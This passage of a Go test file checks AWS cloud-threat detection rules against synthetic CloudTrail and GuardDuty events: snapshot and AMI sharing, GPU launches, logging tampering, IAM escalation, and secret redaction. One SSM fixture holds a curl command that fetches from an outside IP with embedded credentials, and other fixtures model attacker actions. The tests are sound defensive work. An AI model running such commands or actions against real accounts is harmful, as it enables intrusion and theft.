				"snapshot_id": "snap-0abcdef1234567890", "external_account": "true",
				"user_arn": "arn:aws:iam::123456789012:user/compromised-ops",
			},
		},
		// Positive 2: Public AMI share.
		{
			ID: "ec2-pos-ami-pub", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(20 * time.Second), NetworkSource: "203.0.113.80",
			Extra: map[string]string{
				"event_name": "ModifyImageAttribute", "account_id": "123456789012", "aws_region": "us-east-1",
				"public_access":  "true",
				"request_params": `{"imageId":"ami-0123456789abcdef0"}`,
			},
		},
		// Positive 3: GPU p4d.24xlarge RunInstances.
		{
			ID: "ec2-pos-gpu-p4d", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(30 * time.Second), NetworkSource: "203.0.113.81",
			Extra: map[string]string{
				"event_name": "RunInstances", "account_id": "123456789012", "aws_region": "ap-southeast-1",
				"instance_type": "p4d.24xlarge",
				"user_arn":      "arn:aws:iam::123456789012:user/compromised-key",
			},
		},
		// Positive 4: Accelerated g5.4xlarge RunInstances.
		{
			ID: "ec2-pos-gpu-g5", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(40 * time.Second), NetworkSource: "203.0.113.81",
			Extra: map[string]string{
				"event_name": "RunInstances", "account_id": "123456789012", "aws_region": "eu-central-1",
				"instance_type": "g5.4xlarge",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("expected 4 findings, got %d: %+v", len(got), got)
	}
	byEvent := map[string]model.Finding{}
	for _, f := range got {
		byEvent[f.SupportingEvents[0]] = f
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
	}
	if !containsStr(byEvent["ec2-pos-snap-ext"].Techniques, "T1578.001") {
		t.Errorf("expected T1578.001 for snapshot share, got %v", byEvent["ec2-pos-snap-ext"].Techniques)
	}
	if !containsStr(byEvent["ec2-pos-ami-pub"].Techniques, "T1578.001") {
		t.Errorf("expected T1578.001 for AMI share, got %v", byEvent["ec2-pos-ami-pub"].Techniques)
	}
	if !containsStr(byEvent["ec2-pos-gpu-p4d"].Techniques, "T1496") {
		t.Errorf("expected T1496 for GPU launch, got %v", byEvent["ec2-pos-gpu-p4d"].Techniques)
	}
	if !containsStr(byEvent["ec2-pos-gpu-g5"].Techniques, "T1496") {
		t.Errorf("expected T1496 for g5 launch, got %v", byEvent["ec2-pos-gpu-g5"].Techniques)
	}
}

func TestAWSGuardDutyHighFinding(t *testing.T) {
	rule := awsGuardDutyHighFinding{}
	ts := time.Date(2026, 5, 10, 17, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: low/medium severity (< 7.0).
		{
			ID: "gd-neg-low", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding, Timestamp: ts,
			Extra: map[string]string{
				"finding_id": "gd-1", "finding_type": "Recon:EC2/PortProbeUnprotectedPort",
				"severity_score": "2.0", "severity_band": "low", "account_id": "123456789012",
			},
		},
		{
			ID: "gd-neg-med", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding, Timestamp: ts.Add(time.Second),
			Extra: map[string]string{
				"finding_id": "gd-2", "finding_type": "UnauthorizedAccess:EC2/SSHBruteForce",
				"severity_score": "4.0", "severity_band": "medium", "account_id": "123456789012",
			},
		},
		{
			ID: "gd-neg-border", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding, Timestamp: ts.Add(2 * time.Second),
			Extra: map[string]string{
				"finding_id": "gd-3", "finding_type": "Discovery:IAMUser/AnomalousBehavior",
				"severity_score": "6.9", "severity_band": "medium", "account_id": "123456789012",
			},
		},
		// Positive 1: severity_score 7.5 -> HIGH.
		{
			ID: "gd-pos-high", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.90",
			Extra: map[string]string{
				"cloud_provider": "aws", "finding_id": "gd-high-1",
				"finding_type":   "UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS",
				"severity_score": "7.5", "severity_band": "high",
				"aws_region": "us-east-1", "account_id": "123456789012",
				"title":       "EC2 instance credentials used outside AWS",
				"description": "Credentials observed calling https://user:GuardDutySecret88@example.com/api",
				"principal":   "arn:aws:sts::123456789012:assumed-role/WebRole/i-0123456789abcdef0",
				"remote_ip":   "203.0.113.90", "action_type": "AWS_API_CALL",
			},
		},
		// Positive 2: severity_score 8.5 -> CRITICAL.
		{
			ID: "gd-pos-crit", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding, Timestamp: ts.Add(20 * time.Second), NetworkSource: "203.0.113.91",
			Extra: map[string]string{
				"cloud_provider": "aws", "finding_id": "gd-crit-1",
				"finding_type":   "CryptoCurrency:EC2/BitcoinTool.B!DNS",
				"severity_score": "8.5", "severity_band": "critical",
				"aws_region": "us-west-2", "account_id": "123456789012",
				"title":         "EC2 instance querying cryptocurrency mining pool",
				"resource_type": "Instance", "instance_id": "i-0123456789abcdef0",
			},
		},
		// Positive 3: Band-only fallback ("high" without numeric score) -> HIGH.
		{
			ID: "gd-pos-band-high", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"finding_id": "gd-band-1", "finding_type": "Stealth:IAMUser/CloudTrailLoggingDisabled",
				"severity_band": "high", "account_id": "123456789012",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	byEvent := map[string]model.Finding{}
	for _, f := range got {
		byEvent[f.SupportingEvents[0]] = f
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high confidence, got %s", f.SupportingEvents[0], f.Confidence)
		}
		if !containsStr(f.Techniques, "T1078.004") {
			t.Errorf("expected T1078.004, got %v", f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "GuardDutySecret88") {
			t.Errorf("GuardDuty secret leaked unredacted: %s", f.Description)
		}
	}
	if byEvent["gd-pos-high"].Severity != model.SeverityHigh {
		t.Errorf("expected high for 7.5, got %s", byEvent["gd-pos-high"].Severity)
	}
	if byEvent["gd-pos-crit"].Severity != model.SeverityCritical {
		t.Errorf("expected critical for 8.5, got %s", byEvent["gd-pos-crit"].Severity)
	}
	if byEvent["gd-pos-band-high"].Severity != model.SeverityHigh {
		t.Errorf("expected high for band-only high, got %s", byEvent["gd-pos-band-high"].Severity)
	}
}

func TestCloudAWS_ZeroTimestamps_InputsEquivalence_AndCatalogBands(t *testing.T) {
	ts := time.Date(2026, 5, 10, 18, 0, 0, 0, time.UTC)

	mixed := []model.Event{
		// 1. Undated CloudTrail tampering (both succeeded and denied).
		{
			ID: "inv-ct-ok", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail,
			Extra: map[string]string{
				"event_name": "StopLogging", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/ops",
			},
		},
		{
			ID: "inv-ct-denied", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail,
			Extra: map[string]string{
				"event_name": "DeleteTrail", "account_id": "123456789012",
				"error_code": "AccessDenied",
			},
		},
		// 2. Undated IAM persistence with password to check redaction.
		{
			ID: "inv-iam-key", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail,
			Extra: map[string]string{
				"event_name": "CreateLoginProfile", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/alice", "target_user": "bob",
				"request_params": `{"userName":"bob","password":"NeverShowCloudSecret1!"}`,
			},
		},
		// 3. Undated IAM privilege escalation.
		{
			ID: "inv-iam-priv", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail,
			Extra: map[string]string{
				"event_name": "AttachUserPolicy", "account_id": "123456789012",
				"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess",
			},
		},
		// 4. Undated Root activity.
		{
			ID: "inv-root", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, NetworkSource: "203.0.113.55",
			Extra: map[string]string{
				"user_identity_type": "Root", "event_name": "ConsoleLogin",
				"account_id": "123456789012", "user_agent": "Mozilla/5.0",
			},
		},
		// 5. Undated SSM remote execution.
		{
			ID: "inv-ssm", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail,
			Extra: map[string]string{
				"event_name": "SendCommand", "account_id": "123456789012",
				"ssm_document": "AWS-RunShellScript",
				"ssm_commands": "curl http://admin:NeverShowCloudSecret1!@203.0.113.9/a",
			},
		},
		// 6. Undated public S3 exposure.
		{
			ID: "inv-s3-pub", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail,
			Extra: map[string]string{
				"event_name": "PutPublicAccessBlock", "account_id": "123456789012",
				"bucket_name": "public-bucket-example", "public_access": "true",
			},
		},
		// 7. Undated EC2 GPU launch.
		{
			ID: "inv-ec2-gpu", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail,
			Extra: map[string]string{
				"event_name": "RunInstances", "account_id": "123456789012",
				"instance_type": "p5.48xlarge",
			},
		},
		// 8. Undated GuardDuty HIGH and CRITICAL findings.
		{
			ID: "inv-gd-hi", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding,
			Extra: map[string]string{
				"finding_id": "gd-inv-1", "finding_type": "UnauthorizedAccess:IAMUser/ConsoleLoginSuccess.B",
				"severity_score": "7.2", "account_id": "123456789012",
			},
		},
		{
			ID: "inv-gd-crit", CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSGuardDutyFinding,
			Extra: map[string]string{
				"finding_id": "gd-inv-2", "finding_type": "Backdoor:EC2/C&CActivity.B!DNS",
				"severity_score": "8.8", "account_id": "123456789012",
			},
		},
		// Noise event outside Cloud AWS Inputs().
		{
			ID: "inv-noise", CaseID: "case-inv-aws", Host: "wkstn01.example.com",
			EventType: model.EventProcessCreate, Timestamp: ts,
			ProcessName: "cmd.exe", CommandLine: "whoami",
		},
	}

	// Add dated Secrets Manager burst + 1 undated secret call to confirm undated
	// secret calls do not corrupt burst windows.
	for i := 0; i < 5; i++ {
		mixed = append(mixed, model.Event{
			ID: fmt.Sprintf("inv-sec-%d", i), CaseID: "case-inv-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Duration(i) * 20 * time.Second),
			Extra: map[string]string{
				"event_name": "GetSecretValue", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/burst-actor",
			},
		})
	}
	mixed = append(mixed, model.Event{
		ID: "inv-sec-undated", CaseID: "case-inv-aws", Host: "aws-123456789012",
		EventType: eventAWSCloudTrail,
		Extra: map[string]string{
			"event_name": "GetSecretValue", "account_id": "123456789012",
			"user_arn": "arn:aws:iam::123456789012:user/burst-actor",
		},
	})

	sevRank := map[string]int{
		model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4,
	}
	confRank := map[string]int{
		model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3,
	}

	src := model.SliceSource(mixed)
	rules := cloudAWSRules()
	if len(rules) != 8 {
		t.Fatalf("expected 8 cloud AWS rules, got %d", len(rules))
	}

	for _, r := range rules {
		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("missing catalog entry for %s", r.ID())
		}

		fullFindings := r.Evaluate(mixed)
		if len(fullFindings) == 0 {
			t.Errorf("expected rule %s to fire on cloud AWS mixed corpus", r.ID())
		}

		in, ok := r.(interface{ Inputs() model.EventFilter })
		if !ok {
			t.Fatalf("rule %s must implement Inputs()", r.ID())
		}
		filtered, err := src.Load(in.Inputs())
		if err != nil {
			t.Fatal(err)
		}
		typedFindings := r.Evaluate(filtered)
		if mustJSON(t, withoutCreatedAt(fullFindings)) != mustJSON(t, withoutCreatedAt(typedFindings)) {
			t.Errorf("rule %s: findings differ between full event set and Inputs() filter", r.ID())
		}

		for _, f := range fullFindings {
			if strings.Contains(f.Title+" "+f.Description, "0001-01-01") {
				t.Errorf("rule %s printed zero year 0001: %s", r.ID(), f.Description)
			}
			if strings.Contains(f.Title+" "+f.Description, "NeverShowCloudSecret1!") {
				t.Errorf("rule %s leaked unredacted secret: %s", r.ID(), f.Description)
			}
			if !f.FirstSeen.IsZero() && f.FirstSeen.Year() < 1900 {
				t.Errorf("rule %s produced invalid FirstSeen year %d", r.ID(), f.FirstSeen.Year())
			}
			if sevRank[f.Severity] < sevRank[doc.BaseSeverity] || sevRank[f.Severity] > sevRank[doc.MaxSeverity] {
				t.Errorf("rule %s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("rule %s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
		}
	}
}
